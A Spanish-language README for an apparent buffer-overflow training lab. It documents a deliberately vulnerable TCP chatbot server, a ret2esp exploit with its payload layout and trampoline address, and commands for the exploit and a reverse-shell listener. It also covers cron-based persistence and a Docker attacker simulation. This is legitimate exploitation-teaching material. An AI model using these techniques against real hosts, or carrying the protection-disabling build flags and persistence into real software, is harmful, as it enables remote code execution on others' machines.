# waifu_bot — Lab de buffer overflow explotable por TCP (i386)

Waifu bot **conversacional** por TCP con un **desbordamiento de pila real**,
explotable desde cualquier máquina, sobreviviendo reinicios, y **sin trampas**:
el servidor no anuncia ninguna dirección al cliente.

## Archivos

| Archivo | Rol |
|---|---|
| `waifu_bot_shell.cpp` | Fuente del servidor vulnerable (diálogo + overflow, TCP :9999) |
| `waifu_bot` | Binario compilado (ELF 32-bit i386 estático) — listo para correr |
| `build.sh` | Recompila el binario y **sincroniza las constantes del exploit** |
| `sync_offsets.py` | Extrae del binario: dirección del trampolín y offset del return |
| `exploit_reverse_waifu.py` | Exploit final (atacante → victima) |
| `handler_waifu.py` | Listener del atacante (recibe la shell y ejecuta comandos) |
| `setup_persistencia.sh` | Instalador de cron `@reboot` + arranca el supervisor (sin root) |
| `supervisar_waifu.sh` | Supervisor: relanza waifu_bot si muere (flock, una instancia) |
| `Dockerfile.atacante` + `simular_atacante_docker.sh` | Simula el ataque desde OTRA máquina |
| `.gitignore` | Excluye artefactos de runtime (log, lock, cachés de python) |

## Cómo se usa

```bash
git clone <este-repo> && cd buffer_overflow
./build.sh                    # (opcional) recompila + sincroniza el exploit
./setup_persistencia.sh       # servicio activo + arranque en boot (sin root)
./simular_atacante_docker.sh  # ataque completo desde "otra máquina"
```

Conversar por mano (o `nc`):

```
$ nc <IP-victima> 9999
Holisamiwis! Que tal?~ Soy tu waifu_bot uwu. Escribime cualquier cosa <3
> hola
Holisami wisuwwy~! Justo estaba pensando en vos >w<
> contame un chiste
¿Que le dice un i386 a otro i386? ¡Nos vemos en el desbordamiento! uwu
> secreto
Shhh... no le digas a nadie, pero cuéntamelo todo... uwu
> (aca va el payload: el overflow real)
```

¿De dónde sale `secreto`? **No lo anuncia el servicio** (ni el saludo ni
`ayuda` lo mencionan): es un secreto de *protocolo* que se descubre con
recon del binario —

```
$ strings waifu_bot | grep -i secreto     # el lab te da el binario
secreto
```

— o con fuzzing (mandar líneas largas y observar el cambio de
comportamiento). Es superficie de protocolo, como los comandos de `HELP`
o `UPLOAD` de cualquier servicio real; no es una fuga de memoria.

A mano, atacante → victima:

```bash
./handler_waifu.py --lport 9444 &
./exploit_reverse_waifu.py --target <IP-victima> --lhost <IP-atacante>
```

## El overflow es verdadero

* La waifu conversa con normalidad (lectura **segura** de líneas, cap 255).
* Si el cliente dice `secreto` —comando de protocolo **no anunciado**,
  descubrible solo con `strings`/fuzzing—, la waifu "escucha con todo el
  corazón": `leer_grande()` hace `recv()` de hasta **412 bytes en un buffer
  de 256** — el desbordamiento de pila de todo estilo brainpan, con las
  mismas condiciones reales: sin canario, sin PIE, pila ejecutable, `-O0`.
* El buffer y el saved EIP/EIP viven en el frame de `leer_grande()`
  (`noinline`): el overflow corrompe **su** dirección de retorno, que salta
  al retornar. `main()` y el bucle de accept quedan intactos; el epílogo
  (`add $0x10,%esp; leave; ret`) no lee ninguna variable pisada.
* Un cliente normal (chiste, saludos, basura) nunca la mata.

## Explotación SIN anunciar direcciones (nada de [DIAG])

Técnica **ret2esp con trampolin dentro del propio binario**:

1. El binario incluye `waifu_jmp_esp()`, una función de 2 bytes
   `jmp *%esp` (+3 bytes de prólogo que el sincronizador evita).
2. El binario es **estático y sin PIE** ⇒ esa dirección de código es
   **la misma en cualquier máquina y después de cualquier reinicio**
   (la ASLR no toca el código no-PIE; funciona incluso con ASLR encendido).
3. Payload: `[relleno 'A' × 280][dir. del trampolin][shellcode]`.
   Al `ret`: EIP → `jmp *%esp`, y ESP ya apunta justo después del slot del
   trampolin = el shellcode. **Ninguna dirección del stack viaja por la red.**
4. `build.sh` → `sync_offsets.py` lee el binario recién compilado
   (`nm` + `objdump`) y reescribe `DEFAULT_RET` / `DEFAULT_GADGET` en el
   exploit: una sola fuente de verdad, cero intervención manual. Si se
   recompila con otro layout, el exploit se actualiza solo.

Además:

* Shellcode de reverse shell i386 **verificado bit a bit contra gcc** durante
  el desarrollo: el bug clásico era empujar el `sockaddr_in` de 8 bytes
  detrás de un solo `0x68` (`push imm32` consume 4) y los bytes sobrantes de
  la IP se ejecutaban como instrucciones (segfault). Fix: dos `imm32`
  separados (IP y family+puerto).
* Syscalls i386 verificados contra `syscall_32.tbl`: `dup2`=63 directo,
  `socket`/`connect` vía `socketcall`(102), `execve`=11.
* Build: `-O0 -m32 -fno-stack-protector -no-pie -z execstack
  -Wl,-z,norelro` → ELF 32-bit i386, pila RWE, portable.

## Persistencia (sobrevive reinicios y exploits)

* Arranque en boot **sin root**: `setup_persistencia.sh` añade al crontab
  `@reboot /home/debian/buffer_overflow/supervisar_waifu.sh`.
* Tras un exploit exitoso el proceso queda reemplazado por `/bin/sh`
  (execve) y muere al cerrar la sesión: `supervisar_waifu.sh` lo relanza en
  ~1 s (verificado en el log: `salio (rc=0); relanzando en 1s`).
* Los sockets del servidor usan `FD_CLOEXEC`: el execve del exploit no deja
  shells huérfanos ocupando el puerto 9999 (si lo hicieran, las conexiones
  siguientes quedarían encoladas sin nadie que las acepte).
* Verificado: **dos exploits consecutivos con respawn de por medio**, ambos
  exitosos, sin shells huérfanas.

## "Otra máquina" simulada (Docker)

`simular_atacante_docker.sh` lanza el contenedor `waifu-atacante`
(`debian:trixie-slim` + python3) con su propia pila TCP/IP:

1. El handler escucha en la IP del contenedor (p. ej. `172.17.0.3:9444`).
2. El exploit conversa con la víctima en `172.17.0.1:9999` (el host),
   pide el secreto y envía el payload.
3. La víctima hace `connect()` de vuelta a `172.17.0.3:9444` → **RCE real
   verificado**: el handler imprime `id`, `hostname`, `uname -a` ejecutados
   en la máquina victima.

Cualquier máquina de la red sirve igual: basta alcanzar el puerto 9999 de la
víctima y tener un listener en su propia IP (el shellcode se recompila para
ese IP:puerto; las constantes de binario viajan con `build.sh`).

## Verificaciones hechas

* `file waifu_bot` → ELF 32-bit i386 estático; `readelf -lW` → GNU_STACK RWE.
* Diálogo completo por cliente python: saludos, chiste, te amo, gracias,
  basura, despedida — todas responden; el servidor sobrevive.
* El comando `secreto` **no se anuncia**: el saludo y la ayuda no lo
  mencionan (verificado por cliente + `strings`: la palabra queda solo en
  `.rodata`, descubrible por recon del binario o fuzzing).
* Caso borde: pedir `secreto` y desconectarse sin payload → no crashea.
* Trampolin: `objdump` confirma `ff e4` en `0x08049973` (entrada de función
  `0x08049970` + prólogo de 3 bytes, evitado por `sync_offsets.py`).
* Exploit local (127.0.0.1) → reverse shell, `uid=1000(debian)`.
* Exploit **con ASLR encendido** y stack re-aleatorizado por respawn →
  sigue funcionando (no depende de direcciones del stack).
* Exploit desde contenedor Docker → shell recibida desde 172.17.0.1.
* Exploit desde otra máquina real de la red → reverse shell recibida.
* `kill` del servicio → respawn automático en ~1 s (supervisor + cron).